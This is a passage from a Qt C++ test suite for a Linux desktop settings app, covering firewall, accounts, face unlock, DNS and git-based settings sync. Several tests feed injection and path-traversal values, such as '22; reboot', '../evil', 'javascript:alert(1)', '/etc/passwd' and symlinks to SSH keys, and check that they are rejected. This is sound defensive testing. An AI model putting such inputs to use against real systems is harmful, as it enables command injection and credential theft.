        QCOMPARE(store.read("backstage.learn"), QVariant(false));
        // Without the helper nothing is claimed.
        QVERIFY(!store.read("backstage.cores").isValid());
        QCOMPARE(store.write("backstage.learn", true), QString());
        QCOMPARE(sys.calls.last(), QString("reynard-backstage set learn on"));
        QCOMPARE(store.write("backstage.battery", "pause"), QString());
        QCOMPARE(sys.calls.last(), QString("reynard-backstage set battery pause"));
        QVERIFY(!store.write("backstage.battery", "explode").isEmpty());
        const QVariantList rules = store.list("backstage").toList();
        QCOMPARE(rules.size(), 2);
        QCOMPARE(rules.first().toMap().value("iconFile").toString(), paths.state + "/reynard/current/icons/steam.svg");
        const auto done = [&store, &sys](const QString &action, const QVariantList &args) {
            return store.act(action, args).isEmpty() ? sys.calls.last() : QStringLiteral("failed");
        };
        QCOMPARE(done("backstage.rule", {"steam", "leave"}), QString("reynard-backstage full steam"));
        QCOMPARE(done("backstage.rule", {"steam", "usual"}), QString("reynard-backstage allow steam"));
        QCOMPARE(done("backstage.rule", {"steam", "pause"}), QString("reynard-backstage limit steam --hidden pause"));
        QCOMPARE(done("backstage.reset", {"steam"}), QString("reynard-backstage reset steam"));
        QCOMPARE(done("backstage.forget", {}), QString("reynard-backstage forget"));
    }

    void faceUnlockIsAskedOnStandardInput() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString ask = "reynard-security-face --ask";
        sys.answer(ask, "{\"state\":\"is\",\"looks\":[\"Usual look\"],\"camera\":{\"name\":\"Webcam\",\"infrared\":false},\"lock\":true,\"poker\":false}");
        Store store(pathsIn(dir), sys.exec());
        const auto asked = [&](const QString &action, const QVariantList &args) {
            sys.inputs.clear();
            const QString error = store.act(action, args);
            return error.isEmpty() ? QString::fromUtf8(sys.inputs.value(ask)) : error;
        };
        QCOMPARE(store.list("face").toMap().value("looks").toStringList(), QStringList{"Usual look"});
        QCOMPARE(asked("face.switch", {"sudo", true, "it's \"mine\""}), QString("{\"do\":\"switch\",\"for\":\"sudo\",\"on\":true,\"password\":\"it's \\\"mine\\\"\"}"));
        QCOMPARE(asked("face.switch", {"sudo", false, "typed"}), QString("{\"do\":\"switch\",\"for\":\"sudo\",\"on\":false}"));
        QCOMPARE(asked("face.poker", {true, "x"}), QString("{\"do\":\"poker\",\"on\":true,\"password\":\"x\"}"));
        QCOMPARE(asked("face.forget", {""}), QString("{\"do\":\"forget\"}"));
        QCOMPARE(asked("face.forget", {"Hat"}), QString("{\"do\":\"forget\",\"name\":\"Hat\"}"));
        QVERIFY(!store.act("face.switch", {"everything", true, "x"}).isEmpty());
        // The password is never on a command line, where others can read it.
        QVERIFY(!sys.calls.join(' ').contains("mine"));
        sys.answers.insert(ask, ProcResult{true, 1, {}, "Wrong password.\n"});
        QCOMPARE(store.act("face.poker", {true, "x"}), QString("Wrong password."));
    }

    void accountsAreChangedByReynardUser() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("reynard-user list --json", R"([{"user":"ann","name":"Ann Lee","picture":"/nowhere.png","admin":true,"signedIn":true,"you":true}])");
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap ann = store.list("users").toList().value(0).toMap();
        QCOMPARE(ann.value("name").toString(), QString("Ann Lee"));
        QCOMPARE(ann.value("picture").toString(), QString());
        const auto done = [&](const QString &action, const QVariantList &args) {
            sys.calls.clear();
            const QString error = store.act(action, args);
            return error.isEmpty() ? sys.calls.join('|') : "failed";
        };
        const QString add = "reynard-user add bob --name Bob Ray --admin";
        QCOMPARE(done("users.add", {"bob", "Bob Ray", "it's secret", true}), add);
        // The password is never on a command line, where others can read it.
        QCOMPARE(sys.inputs.value(add), QByteArray("it's secret\n"));
        QCOMPARE(done("users.remove", {"bob", true}), QString("reynard-user remove bob --keep-files"));
        QCOMPARE(done("users.remove", {"bob", false}), QString("reynard-user remove bob"));
        QCOMPARE(done("users.admin", {"bob", false}), QString("reynard-user admin bob off"));
        QCOMPARE(done("users.password", {"bob", "a\nb"}), QString("failed"));
        QCOMPARE(done("users.remove", {"--keep-files", false}), QString("failed"));
        // Closing the password prompt is no error; anything else says why.
        sys.answers.insert("reynard-user admin bob on", ProcResult{true, 126, {}, "Request dismissed\n"});
        QCOMPARE(store.act("users.admin", {"bob", true}), QString());
        sys.answers.insert("reynard-user admin bob on", ProcResult{true, 1, {}, "bob is the only administrator.\n"});
        QCOMPARE(store.act("users.admin", {"bob", true}), QString("bob is the only administrator."));
    }

    void everyOptionCanBeSearchedFor() {
        const QVariantList all = searchEntries(QString(SRCDIR) + "/../src", {{"battery", true}, {"backlight", true}});
        const auto first = [&all](const QString &query) {
            const QVariantList hits = searchFor(all, query);
            return hits.isEmpty() ? QString() : hits.first().toMap().value("target").toString();
        };
        // Panes, pages, and rows of every kind, each where it is.
        QCOMPARE(first("battery"), QString("power"));
        QCOMPARE(first("time zone"), QString("general/datetime#Time zone"));
        QCOMPARE(first("night shift"), QString("displays#Night Shift"));
        QCOMPARE(first("fingerprint"), QString("security#Fingerprint"));
        QCOMPARE(first("restart sound"), QString("general/troubleshooting#Sound"));
        QCOMPARE(first("hey jill"), QString("jill#Answer to \u201CHey Jill\u201D"));
        // The page narrows a word many pages have, and a typo still finds it.
        QVERIFY(first("trackpad scrolling").startsWith("pointer#"));
        QCOMPARE(first("fingerprnit"), first("fingerprint"));
        QCOMPARE(first("capslock"), QString("keyboard#Caps Lock key"));
        QCOMPARE(first("wifi"), QString("wifi"));
        QCOMPARE(first("qqqq"), QString());
        // The words people use for an option that its page calls something else.
        const QList<QPair<QString, QString>> known{
            {"install theme", "appearance/themes"}, {"remove icons", "appearance/icons"}, {"add wallpaper", "wallpaper"},
            {"install screensaver", "lock"}, {"about text", "general/about"}, {"24-hour", "general/datetime"}, {"city", "general/datetime"},
            {"rounded", "appearance"}, {"aspect", "desktop"}, {"crash reports", "notifications"}, {"tpm2", "security"}, {"yubikey", "security"},
            {"autologin", "security"}, {"add user", "users"}, {"units", "general/region"}, {"change password", "security"}, {"default browser", "defaults"},
            {"reset config", "general/troubleshooting"}, {"menu bar", "bar"}, {"github", "security"}};
        for (const auto &[words, place] : known) {
            QStringList places;
            for (const QVariant &hit : searchFor(all, words, 3))
                places << hit.toMap().value("target").toString().section('#', 0, 0);
            QVERIFY2(places.contains(place), qPrintable(words + " finds " + places.join(", ")));
        }
        // What this computer doesn't have isn't offered.
        for (const QVariant &v : all)
            QVERIFY(v.toMap().value("pane").toString() != "camera");
        // Questions a page asks aren't on it, nor is text filled in as it runs.
        for (const QVariant &v : all) {
            const QString label = v.toMap().value("label").toString();
            QVERIFY2(!label.contains('%') && !label.endsWith(QChar(0x2026)), qPrintable(label));
            QVERIFY2(!label.endsWith('?'), qPrintable(label));
        }
    }

    void aRuleCanBeChangedInPlace() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("rule.add", {QVariantMap{{"class", "^(mpv)$"}, {"float", true}}}), QString());
        QCOMPARE(store.act("rule.add", {QVariantMap{{"class", "^(imv)$"}, {"center", true}}}), QString());
        QCOMPARE(store.act("rule.update", {0, QVariantMap{{"class", "steam"}, {"title", "Steam"}, {"tile", true}}}), QString());
        const QJsonArray rules = store.managedState().value("windowRules").toArray();
        QCOMPARE(rules.size(), 2);
        QCOMPARE(rules[0].toObject().value("class").toString(), QString("steam"));
        QVERIFY(!rules[0].toObject().contains("float"));
        QCOMPARE(rules[1].toObject().value("class").toString(), QString("^(imv)$"));
        const QString lua = readText(store.managedLuaPath());
        QVERIFY(lua.contains(R"(o.window({ class = "steam", title = "Steam" }, { tile = true }))"));
        QVERIFY(!lua.contains("mpv"));
        QVERIFY(store.act("rule.update", {7, QVariantMap{{"class", "x"}, {"float", true}}}).contains("gone"));
        QVERIFY(store.act("rule.update", {0, QVariantMap{{"float", true}}}).contains("Choose an app"));
    }

    void aClassPatternNamesTheAppsItMatches() {
        const QVariantList installed{
            QVariantMap{{"id", "steam"}, {"name", "Steam"}, {"icon", "steam"}, {"wmClass", "steam"}},
            QVariantMap{{"id", "brave-browser"}, {"name", "Brave"}, {"wmClass", "brave-browser"}},
            QVariantMap{{"id", "chromium"}, {"name", "Chromium"}, {"wmClass", "chromium"}},
            QVariantMap{{"id", "hidden"}, {"name", "Hidden"}, {"wmClass", "steamwebhelper"}, {"hidden", true}},
        };
        QCOMPARE(Store::appForPattern(installed, "steam").value("appName").toString(), QString("Steam"));
        QCOMPARE(Store::appForPattern(installed, "^(steam)$").value("appIcon").toString(), QString("steam"));
        // Hyprland matches the whole class, so "steam" isn't steamwebhelper.
        QCOMPARE(Store::appForPattern(installed, "steam.*").value("appName").toString(), QString("Steam"));
        QCOMPARE(Store::appForPattern(installed, "(chromium|brave-browser)").value("appNames").toStringList(),
                 QStringList({"Brave", "Chromium"}));
        QVERIFY(Store::appForPattern(installed, "mpv").isEmpty());
        QVERIFY(Store::appForPattern(installed, "(").isEmpty());
    }

    void reynardsOwnRulesAreListed() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/default/hypr/apps/steam.lua", "o.window(\"steam\", { float = true })\n");
        writeText(dir.path() + "/config/hypr/input.lua", "-- mine\n");
        // What Hyprland's Lua hands back after running the files.
        sys.answerPrefix("hyprctl repl ", R"([
            {"file":"apps/steam.lua","source":"reynard","match":{"class":"steam"},"rules":{"float":true}},
            {"file":"apps/steam.lua","source":"reynard","match":{"class":"steam","title":"Steam"},"rules":{"center":true}},
            {"file":"apps/steam.lua","source":"reynard","match":{"class":"steam","title":"Steam"},"rules":{"size":[1100,700]}},
            {"file":"windows.lua","source":"reynard","match":{"tag":"floating-window"},"rules":{"float":true}},
            {"file":"windows.lua","source":"reynard","match":{"class":".*"},"rules":{"suppress_event":"maximize"}},
            {"file":"apps/bitwarden.lua","source":"reynard","match":{"class":"^([bB]itwarden)$"},"rules":{"tag":"+floating-window"}},
            {"file":"~/.config/hypr/input.lua","source":"config","match":{"class":"mpv"},"rules":{"workspace":"3"}}
        ])");
        Store store(pathsIn(dir), sys.exec());
        const QVariantList others = store.list("windowRules").toMap().value("others").toList();

        // The files ran in Hyprland: Reynard's, then the user's, not Settings' own.
        const QString call = sys.calls.filter("hyprctl repl ").value(0);
        QVERIFY(call.contains(dir.path() + "/reynard/default/hypr/apps/steam.lua"));
        QVERIFY(call.contains(dir.path() + "/config/hypr/input.lua"));
        QVERIFY(!call.contains("den.lua"));

        // Rules for every window or a tag alone aren't an app's; the two
        // lines for Steam's main window read as one rule.
        QCOMPARE(others.size(), 4);
        const QVariantMap main = others[1].toMap();
        QCOMPARE(main.value("title").toString(), QString("Steam"));
        QVERIFY(main.value("rules").toMap().value("center").toBool());
        QCOMPARE(main.value("rules").toMap().value("size").toList().value(0).toInt(), 1100);
        // A rule that only adds a tag reads as what the tag does.
        const QVariantMap bitwarden = others[2].toMap();
        QVERIFY(bitwarden.value("rules").toMap().value("float").toBool());
        QVERIFY(!bitwarden.value("rules").toMap().contains("tag"));
        QCOMPARE(others[3].toMap().value("source").toString(), QString("config"));
    }

    void nightShiftScheduleOwnsHyprsunsetConf() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/hypr/hyprsunset.conf", "# mine\nprofile {\n    time = 07:00\n    identity = true\n}\n");
        writeText(dir.path() + "/reynard/config/hypr/hyprsunset.conf", "# reynard default\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("display.nightStart", "21:30"), QString());
        // Changing a time while the schedule is off leaves the file alone.
        QVERIFY(readText(dir.path() + "/config/hypr/hyprsunset.conf").startsWith("# mine"));
        QCOMPARE(store.write("display.nightSchedule", true), QString());
        const QString conf = readText(dir.path() + "/config/hypr/hyprsunset.conf");
        QVERIFY(conf.contains("time = 21:30\n    temperature = 4000"));
        QVERIFY(conf.contains("time = 07:00\n    identity = true"));
        QCOMPARE(QDir(dir.path() + "/config/hypr").entryList({"hyprsunset.conf.bak.*"}).size(), 1);
        QVERIFY(sys.calls.contains("reynard-restart-hyprsunset"));
        QVERIFY(readText(store.managedLuaPath()).contains(R"(o.launch_on_start("hyprsunset"))"));
        QCOMPARE(store.write("display.nightTemperature", 3000), QString());
        QVERIFY(readText(dir.path() + "/config/hypr/hyprsunset.conf").contains("temperature = 3000"));
        QCOMPARE(store.write("display.nightSchedule", false), QString());
        QCOMPARE(readText(dir.path() + "/config/hypr/hyprsunset.conf"), QString("# reynard default\n"));
        QVERIFY(!readText(store.managedLuaPath()).contains("hyprsunset"));
    }

    void menuEntryKeepsTheRestOfTheFile() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/reynard/extensions/reynard-menu.jsonc";
        writeText(menu, "{\n  // my entries\n  \"mine\": {\"label\":\"Mine\"}\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("integration.menuEntry"), QVariant(false));
        QCOMPARE(store.write("integration.menuEntry", true), QString());
        QCOMPARE(store.read("integration.menuEntry"), QVariant(true));
        QVERIFY(readText(menu).contains("// my entries"));
        QCOMPARE(store.write("integration.menuEntry", true), QString());
        QCOMPARE(readText(menu).count("setup.den"), 1);
        QCOMPARE(store.write("integration.menuEntry", false), QString());
        QCOMPARE(readText(menu), QString("{\n  // my entries\n  \"mine\": {\"label\":\"Mine\"}\n}\n"));
    }

    void privilegedActionsAreChecked() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString fakeFw = dir.path() + "/bin/firewall-cmd";
        writeText(fakeFw, "#!/bin/sh\n");
        QFile::setPermissions(fakeFw, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        const QByteArray oldPath = qgetenv("PATH");
        qputenv("PATH", (dir.path() + "/bin").toUtf8() + ":" + oldPath);
        sys.answer("systemctl is-active firewalld", "active");
        sys.answer("firewall-cmd --list-ports", "22/tcp 6000-6010/udp");

        QStringList ports;
        Store store(pathsIn(dir), sys.exec(), writeNmSecret, [&ports](bool open, const QStringList &specs) {
            ports << (open ? "open " : "close ") + specs.join(' ');
            return QString();
        });
        const QVariantMap fw = store.list("firewall").toMap();
        QCOMPARE(fw.value("installed"), QVariant(true));
        QCOMPARE(fw.value("enabled"), QVariant(true));
        const QVariantList fwRules = fw.value("rules").toList();
        QCOMPARE(fwRules.size(), 2);
        QCOMPARE(fwRules[0].toMap().value("port"), QVariant("22"));
        QCOMPARE(fwRules[0].toMap().value("proto"), QVariant("tcp"));
        QCOMPARE(fwRules[1].toMap().value("port"), QVariant("6000-6010"));
        QCOMPARE(fwRules[1].toMap().value("proto"), QVariant("udp"));
        qputenv("PATH", oldPath);

        QCOMPARE(store.act("firewall.enable", {}), QString());
        QVERIFY(sys.calls.contains("pkexec systemctl enable --now firewalld"));
        QCOMPARE(store.act("firewall.disable", {}), QString());
        QVERIFY(sys.calls.contains("pkexec systemctl disable --now firewalld"));
        // Running, firewalld is asked itself; off, its saved rules are edited.
        QCOMPARE(store.act("firewall.allow", {"6000:6010", "any"}), QString());
        QCOMPARE(ports, QStringList{"open 6000-6010/tcp 6000-6010/udp"});
        QCOMPARE(store.act("firewall.delete", {"6000:6010", "udp", "allow"}), QString());
        QCOMPARE(ports.last(), QString("close 6000-6010/udp"));
        sys.answer("systemctl is-active firewalld", "inactive");
        QCOMPARE(store.act("firewall.allow", {"6000", "any"}), QString());
        QVERIFY(sys.calls.contains("pkexec firewall-offline-cmd --add-port=6000/tcp --add-port=6000/udp"));
        QCOMPARE(ports.size(), 2);
        QVERIFY(store.act("firewall.allow", {"22; reboot", "tcp"}).contains("port"));
        QVERIFY(store.act("firewall.delete", {"22", "tcp", "--force"}).contains("Unknown rule"));
        QVERIFY(store.act("printer.remove", {"-x everything"}).contains("Unknown printer"));
        QCOMPARE(store.act("printer.default", {"Office_HP"}), QString());
        QVERIFY(sys.calls.contains("lpoptions -d Office_HP"));
        QCOMPARE(store.act("mime.set", {"pdf", "org.gnome.Evince"}), QString());
        QVERIFY(sys.calls.contains("xdg-mime default org.gnome.Evince.desktop application/pdf"));
        QVERIFY(store.act("mime.set", {"pdf", "../evil"}).contains("Unknown app"));
        QVERIFY(store.act("theme.remove", {"tokyo-night"}).contains("Only themes you added"));
        QVERIFY(store.act("webapp.add", {"Mail", "javascript:alert(1)", ""}).contains("https://"));
        QVERIFY(store.act("launch", {"channel:dev"}).contains("Unknown channel"));
    }

    // A theme with both halves shows a picture of each, its own files first,
    // and moving one of Auto's times keeps the other.
    void themesHaveHalvesAndTimes() {
        QTemporaryDir dir;
        FakeSystem sys;
        const Paths paths = pathsIn(dir);
        Store store(paths, sys.exec());
        sys.answer("reynard-theme-list --table", "github\tGitHub\tdark light\nlemon\tLemon\tlight\n");
        sys.answer("reynard-theme-current", "GitHub");
        writeText(paths.reynard + "/themes/github/dark/preview.png", "x");
        writeText(paths.reynard + "/themes/github/light/backgrounds/1-github.webp", "x");
        writeText(paths.reynard + "/themes/lemon/preview.png", "x");
        const QVariantList themes = store.list("themes").toList();
        QCOMPARE(themes.size(), 2);
        const QVariantMap github = themes[0].toMap(), lemon = themes[1].toMap();
        QVERIFY(github.value("current").toBool() && !lemon.value("current").toBool());
        QVERIFY(github.value("preview").toString().endsWith("/github/dark/preview.png"));
        QVERIFY(github.value("lightPreview").toString().endsWith("/github/light/backgrounds/1-github.webp"));
        QVERIFY(lemon.value("preview").toString().endsWith("/lemon/preview.png"));
        QCOMPARE(lemon.value("lightPreview").toString(), QString());

        QCOMPARE(store.read("appearance.themeMode").toString(), QString("dark"));
        writeText(paths.config + "/reynard/theme.json", "{\"mode\":\"auto\",\"light\":\"07:30\",\"dark\":\"21:00\"}");
        QCOMPARE(store.read("appearance.themeMode").toString(), QString("auto"));
        QCOMPARE(store.write("appearance.lightFrom", "sunrise"), QString());
        QVERIFY(sys.calls.contains("reynard-theme-mode times sunrise 21:00"));
    }

    void dnsTakesPresetsAndTypedServers() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("network.dns", "Google"), QString());
        QVERIFY(sys.calls.contains("reynard-dns Google"));
        QVERIFY(store.write("network.dns", "8.8.8.8").contains("not one of"));
        sys.answer("reynard-dns --servers", "1.1.1.1 9.9.9.9\n");
        QCOMPARE(store.list("dnsServers").toString(), QString("1.1.1.1 9.9.9.9"));
        QCOMPARE(store.act("dns.custom", {"1.1.1.1 9.9.9.9"}), QString());
        QVERIFY(sys.calls.contains("reynard-dns Custom 1.1.1.1 9.9.9.9"));
        sys.answers.insert("reynard-dns Custom foo", ProcResult{true, 2, {}, "foo is not an IP address\n"});
        QVERIFY(store.act("dns.custom", {"foo"}).contains("foo is not an IP address"));
        // The password prompt was closed.
        sys.answer("reynard-dns Custom 8.8.8.8", {}, 126);
        QCOMPARE(store.act("dns.custom", {"8.8.8.8"}), QString());
    }

    void exportLeavesTheMachineBehindAndImportRoundTrips() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hostnamectl hostname", "my-laptop");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("shortcut.add", {"SUPER + E", "Files", "launch", "nautilus.desktop"}), QString());
        const QString file = dir.path() + "/export.json";
        QCOMPARE(store.act("settings.export", {file}), QString());
        const QJsonObject doc = QJsonDocument::fromJson(readText(file).toUtf8()).object();
        QCOMPARE(doc.value("app").toString(), QString("den"));
        QVERIFY(!doc.value("settings").toObject().contains("general.hostname"));
        QCOMPARE(doc.value("managed").toObject().value("bindings").toArray().size(), 1);

        QTemporaryDir other;
        FakeSystem sys2;
        Store fresh(pathsIn(other), sys2.exec());
        QCOMPARE(fresh.act("settings.import", {file}), QString());
        QCOMPARE(fresh.managedState().value("bindings").toArray().size(), 1);
        writeText(other.path() + "/not-ours.json", "{\"app\":\"other\"}");
        QVERIFY(fresh.act("settings.import", {other.path() + "/not-ours.json"}).contains("not a Settings export"));
    }

    void importReloadsHyprlandOnce() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QString file = dir.path() + "/settings.json";
        writeText(file, R"({"app":"den","version":1,"settings":{"desktop.borderSize":3,"keyboard.repeatRate":40,"desktop.gapsInner":7}})");
        QCOMPARE(store.act("settings.import", {file}), QString());
        QCOMPARE(sys.calls.count("hyprctl reload"), 1);
        QCOMPARE(store.managedState().value("hypr").toObject().size(), 3);
    }

    // ---- Sync -------------------------------------------------------------------
    void syncKeepsThePersonAndLeavesTheMachine() {
        QCOMPARE(Store::miseTools("[env]\nA = \"1\"\n[tools]\nnode = \"22\" # lts\n'cargo:x' = ['1', '2']\n"
                                  "python = { version = \"3.12\" }\n"),
                 (QStringList{"node@22", "cargo:x@latest", "python@latest"}));
        for (const char *id : {"power.batteryProfile", "power.acProfile", "display.mirror", "display.laptopScreen",
                               "notifications.doNotDisturb", "sound.output", "wifi.enabled"})
            QVERIFY2(Store::isMachineSpecific(id), id);
        QVERIFY(!Store::isMachineSpecific("appearance.theme"));
    }

    void syncSnapshotHoldsPartsAndKeepsSkippedOnes() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        writeText(p.config + "/reynard/shell.json", R"({"bar":{"position":"bottom"},"idle":{"lock":300},"dock":{"pinned":["a"]}})");
        writeText(p.config + "/reynard/extensions/reynard-menu.jsonc", "{\n  \"setup\": { \"when\": \"false\" }\n}\n");
        writeText(p.config + "/mise/config.toml", "[tools]\nnode = \"22\"\n\"npm:x\" = \"latest\"\n[settings]\nfoo = 1\n");
        for (const char *f : {"bindings.lua", "monitors.lua", "den.lua", "hyprsunset.conf", "bindings.lua.bak.1788345603",
                              "hyprland.lua.den.bak", "keybindings-editor/overrides.lua", "keybindings-editor/.lock"})
            writeText(p.config + "/hypr/" + f, QByteArray("-- ") + f);
        const QString out = dir.path() + "/snap";
        writeText(out + "/dotfiles/kept.txt", "from another computer");

        QCOMPARE(store.writeSyncSnapshot(out, {"dotfiles"}, {}), QString());
        const QJsonObject settings = QJsonDocument::fromJson(readText(out + "/settings.json").toUtf8()).object();
        QVERIFY(settings.contains("settings"));
        QVERIFY(!settings.contains("exported"));
        QVERIFY(!settings.value("settings").toObject().contains("general.hostname"));
        const QJsonObject shell = QJsonDocument::fromJson(readText(out + "/desktop/shell.json").toUtf8()).object();
        QCOMPARE(shell.value("bar").toObject().value("position").toString(), QString("bottom"));
        QVERIFY(!shell.contains("idle"));
        QVERIFY(readText(out + "/desktop/menu.jsonc").contains("\"setup\""));
        QCOMPARE(readText(out + "/apps/mise.txt"), QString("node@22\nnpm:x@latest\n"));
        // Hyprland's files travel, but not the displays, what Settings
        // generates, backups, or locks.
        QCOMPARE(QDir(out + "/hypr").entryList(QDir::Files | QDir::Hidden), QStringList{"bindings.lua"});
        QCOMPARE(QDir(out + "/hypr/keybindings-editor").entryList(QDir::Files | QDir::Hidden), QStringList{"overrides.lua"});
        // Left out here, so what the repository has stays.
        QCOMPARE(readText(out + "/dotfiles/kept.txt"), QString("from another computer"));
    }

    void syncUploadWaitsForNewerSettings() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        QDir().mkpath(store.syncDir() + "/.git");
        writeText(store.syncStatePath(), "{\"url\":\"https://github.com/me/reynard-sync\",\"branch\":\"main\",\"lastCommit\":\"aaa\"}");
        sys.answer("git -C " + store.syncDir() + " -c core.symlinks=false rev-parse --verify --quiet refs/remotes/origin/main", "bbb\n");

        QCOMPARE(store.act("sync.upload", {"auto"}), QString());
        QVERIFY(store.act("sync.upload", {""}).contains("newer settings"));
        for (const QString &call : sys.calls)
            QVERIFY2(!call.contains(" push ") && !call.contains(" commit "), qPrintable(call));
        const QJsonObject state = QJsonDocument::fromJson(readText(store.syncStatePath()).toUtf8()).object();
        QVERIFY(state.value("pending").toBool());
        QVERIFY(store.syncAuto());
    }

    void syncCopyIsOnlyOpenToYou() {
        const QFileDevice::Permissions ownerOnly = QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner;
        auto mode = [](const QString &path) {
            return QFileInfo(path).permissions() & ~(QFileDevice::ReadUser | QFileDevice::WriteUser | QFileDevice::ExeUser);
        };
        QTemporaryDir dir;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";

        // Connecting clones into a folder that is already private.
        const QString syncDir = p.data + "/den/sync";
        {
            FakeSystem sys;
            const Exec fake = sys.exec();
            QFileDevice::Permissions modeAtClone;
            Exec exec = [&](const QString &program, const QStringList &args, int t, const QByteArray &in) {
                if (args.contains("clone")) {
                    modeAtClone = mode(syncDir);
                    QDir().mkpath(syncDir + "/.git");
                }
                return fake(program, args, t, in);
            };
            Store store(p, exec);
            QCOMPARE(store.syncDir(), syncDir);
            QCOMPARE(store.act("sync.connect", {"https://github.com/me/reynard-sync"}), QString());
            QCOMPARE(modeAtClone, ownerOnly);
            QCOMPARE(mode(syncDir), ownerOnly);
        }
    }

    void syncRestoresNewFilesOnlyOpenToYou() {
        const mode_t umaskWas = umask(022);
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        sys.answer("git -C " + store.syncDir() + " -c core.symlinks=false rev-parse --verify --quiet refs/remotes/origin/main", "bbb\n");
        writeText(store.syncStatePath(), "{\"url\":\"https://github.com/me/reynard-sync\",\"branch\":\"main\"}");
        const QString repo = store.syncDir();
        writeText(repo + "/dotfiles/.config/tool/api-key", "secret");
        writeText(repo + "/dotfiles/.local/bin/hello", "#!/bin/sh\n");
        QFile::setPermissions(repo + "/dotfiles/.local/bin/hello", QFile::permissions(repo + "/dotfiles/.local/bin/hello") | QFileDevice::ExeOwner);
        writeText(repo + "/dotfiles/.zshrc", "new");
        writeText(repo + "/hypr/bindings.lua", "-- theirs");
        writeText(repo + "/dotfiles.json", "[\".config/tool/api-key\",\".local/bin/hello\",\".zshrc\"]");
        // A file already here keeps its permissions.
        writeText(p.home + "/.zshrc", "old");
        const QFileDevice::Permissions zshrcWas = QFile::permissions(p.home + "/.zshrc");

        QCOMPARE(store.act("sync.apply", {}), QString());
        umask(umaskWas);
        auto mode = [](const QString &path) {
            return QFileInfo(path).permissions() & ~(QFileDevice::ReadUser | QFileDevice::WriteUser | QFileDevice::ExeUser);
        };
        QCOMPARE(readText(p.home + "/.config/tool/api-key"), QString("secret"));
        QCOMPARE(mode(p.home + "/.config/tool/api-key"), QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        QCOMPARE(mode(p.home + "/.local/bin/hello"), QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner);
        QCOMPARE(mode(p.config + "/hypr/bindings.lua"), QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        QCOMPARE(readText(p.home + "/.zshrc"), QString("new"));
        QCOMPARE(QFile::permissions(p.home + "/.zshrc"), zshrcWas);
    }

    void syncOnlySignsInToGitHubWithGh() {
        if (QStandardPaths::findExecutable("gh").isEmpty())
            QSKIP("gh isn't installed");
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        const Exec fake = sys.exec();
        const QString syncDir = p.data + "/den/sync";
        Store store(p, [&](const QString &program, const QStringList &args, int t, const QByteArray &in) {
            if (args.contains("clone"))
                QDir().mkpath(syncDir + "/.git");
            return fake(program, args, t, in);
        });
        QCOMPARE(store.act("sync.connect", {"https://git.example.com/me/reynard-sync"}), QString());
        writeText(store.syncStatePath(), "{\"url\":\"https://git.example.com/me/reynard-sync\",\"branch\":\"main\"}");
        store.act("sync.apply", {});
        int signedIn = 0;
        for (const QString &call : sys.calls) {
            // gh, which would answer any host with GH_ENTERPRISE_TOKEN, is
            // only asked about github.com.
            QVERIFY2(!call.contains("credential.helper=!"), qPrintable(call));
            if (call.contains("credential.https://github.com.helper=!"))
                ++signedIn;
        }
        QVERIFY(signedIn >= 2);
    }

    void aRepositoryCantReachOutsideItself() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        sys.answer("git -C " + store.syncDir() + " -c core.symlinks=false rev-parse --verify --quiet refs/remotes/origin/main", "bbb\n");
        writeText(store.syncStatePath(), "{\"url\":\"https://github.com/me/reynard-sync\",\"branch\":\"main\",\"lastCommit\":\"bbb\"}");
        const QString repo = store.syncDir();
        QDir().mkpath(repo + "/.git");
        writeText(p.home + "/precious.txt", "mine");
        writeText(p.home + "/.ssh/id_ed25519", "key");
        writeText(p.home + "/.config/gh/hosts.yml", "token");
        // A linked part, a linked file, and paths to keys, all from the repository.
        QVERIFY(QFile::link(p.home, repo + "/dotfiles"));
        QDir().mkpath(repo + "/hypr");
        QVERIFY(QFile::link(p.home + "/.ssh/id_ed25519", repo + "/hypr/x.conf"));
        writeText(repo + "/dotfiles.json", "[\".ssh/id_ed25519\", \".config/gh\", \".\", \"../outside\", \"/etc/passwd\", \".config/nvim\"]");

        // Every link in the local copy is gone, and only what this computer
        // could add itself is listed for upload.
        const QVariantMap plan = store.syncPlan();
        QCOMPARE(plan.value("dotfilesAdded").toStringList(), QStringList{".config/nvim"});
        QCOMPARE(store.act("sync.apply", {"bbb"}), QString());
        QVERIFY(!QFileInfo(repo + "/dotfiles").isSymLink());
        QVERIFY(!QFileInfo::exists(repo + "/hypr/x.conf"));
        QVERIFY(!QFileInfo::exists(p.config + "/hypr/x.conf"));
        const QJsonObject state = QJsonDocument::fromJson(readText(store.syncStatePath()).toUtf8()).object();
        QCOMPARE(state.value("dotfiles").toArray(), QJsonArray{".config/nvim"});

        // An upload empties the parts of the local copy, never their targets.
